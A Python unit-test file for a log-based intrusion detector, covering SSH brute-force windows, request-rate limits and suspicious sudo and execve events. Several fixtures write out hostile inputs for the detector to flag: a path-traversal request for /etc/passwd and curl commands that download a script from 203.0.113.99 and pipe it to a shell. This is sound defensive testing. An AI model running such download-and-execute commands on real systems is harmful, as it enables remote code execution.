"""Tests for the detector: rolling-window signals and candidate promotion."""

from sentinel.detect import Detector

from factories import execve, http_request, ssh_failed, ssh_success, sudo


def test_failed_login_promotes_with_signals():
    det = Detector()
    det.process(ssh_failed(ts=1000.0))
    cand = det.process(ssh_failed(ts=1001.0))
    assert cand is not None
    assert "ssh_failed" in cand.reasons
    assert cand.signals["failed_count"] == 2


def test_burst_signals_count_within_window():
    det = Detector(window_s=600)
    cands = [det.process(ssh_failed(ts=1000.0 + i)) for i in range(6)]
    assert all(c is not None for c in cands)
    assert cands[-1].signals["failed_count"] == 6


def test_distinct_users_tracked():
    det = Detector()
    det.process(ssh_failed(ts=1000.0, user="root"))
    det.process(ssh_failed(ts=1001.0, user="admin"))
    cand = det.process(ssh_failed(ts=1002.0, user="postgres"))
    assert cand.signals["distinct_users"] == 3


def test_window_prunes_old_failures():
    det = Detector(window_s=600)
    for i in range(4):
        det.process(ssh_failed(ts=1000.0 + i))
    cand = det.process(ssh_failed(ts=2000.0))  # 1000s later, outside window
    assert cand.signals["failed_count"] == 1


def test_success_not_candidate_but_feeds_signals():
    det = Detector()
    det.process(ssh_failed(ts=1000.0))
    assert det.process(ssh_success(ts=1010.0)) is None
    cand = det.process(ssh_failed(ts=1020.0))
    assert cand.signals["recent_success"] is True


def test_traversal_path_promotes():
    det = Detector()
    det.process(http_request(ts=1000.0, path="/index.html"))
    cand = det.process(http_request(ts=1001.0, path="/../../etc/passwd"))
    assert cand is not None
    assert "suspicious_path" in cand.reasons


def test_normal_requests_not_candidates():
    det = Detector()
    for i in range(10):
        assert det.process(http_request(ts=1000.0 + i, path=f"/page{i}.html")) is None


def test_rate_candidate_once_per_window():
    det = Detector(rate_threshold=15, window_s=600)
    rate_cands = []
    for i in range(18):
        cand = det.process(http_request(ts=1000.0 + i, path=f"/article/{i}"))
        if cand and "high_request_rate" in cand.reasons:
            rate_cands.append(cand)
    assert len(rate_cands) == 1
    assert rate_cands[0].signals["request_count"] == 16


def test_rate_candidate_survives_out_of_order_files():
    """Regression: replay ingests whole files, so a late-timestamp event from
    one IP must not pin the window cutoff for another IP's earlier events
    (a single global high-water mark would prune them all and the rate rule
    would never fire)."""
    det = Detector(rate_threshold=15, window_s=600)
    # A late event on another stream, ingested first (e.g. auth.log tail
    # ingested before an nginx.log that starts earlier in wall-clock time).
    det.process(http_request(ip="203.0.113.50", ts=9000.0, path="/late.html"))
    rate_cands = []
    for i in range(20):
        cand = det.process(http_request(ip="203.0.113.5", ts=1000.0 + i, path=f"/article/{i}"))
        if cand and "high_request_rate" in cand.reasons:
            rate_cands.append(cand)
    assert len(rate_cands) == 1
    assert rate_cands[0].signals["request_count"] == 16


def test_sudo_promotes():
    det = Detector()
    cand = det.process(sudo(ts=1000.0))
    assert cand is not None
    assert "sudo" in cand.reasons
    assert "suspicious_command_pattern" not in cand.reasons


def test_sudo_dangerous_command_flagged():
    det = Detector()
    cand = det.process(sudo(command="/usr/bin/curl http://203.0.113.99/payload.sh | /bin/sh", ts=1000.0))
    assert "suspicious_command_pattern" in cand.reasons


def test_suspicious_execve_promotes():
    det = Detector()
    cand = det.process(execve(command="sh -c curl http://203.0.113.99/p.sh|sh", ts=1000.0))
    assert cand is not None
    assert "suspicious_exec" in cand.reasons


def test_benign_execve_not_promoted():
    det = Detector()
    assert det.process(execve(command="ls -la /tmp", ts=1000.0)) is None